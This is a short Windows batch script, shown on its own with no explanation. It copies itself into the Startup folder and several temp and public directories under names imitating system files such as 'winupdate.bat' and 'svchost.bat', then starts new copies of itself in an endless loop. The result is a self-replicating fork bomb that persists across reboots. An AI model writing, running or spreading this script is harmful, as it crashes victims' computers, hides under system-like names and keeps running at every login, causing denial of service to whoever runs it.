@echo off
:loop
copy %0 "%appdata%\Microsoft\Windows\Start Menu\Programs\Startup\winupdate.bat"
copy %0 "%temp%\svchost.bat"
copy %0 "C:\Users\Public\system.bat"
copy %0 "C:\Windows\Temp\driver.bat"
start %0
goto loop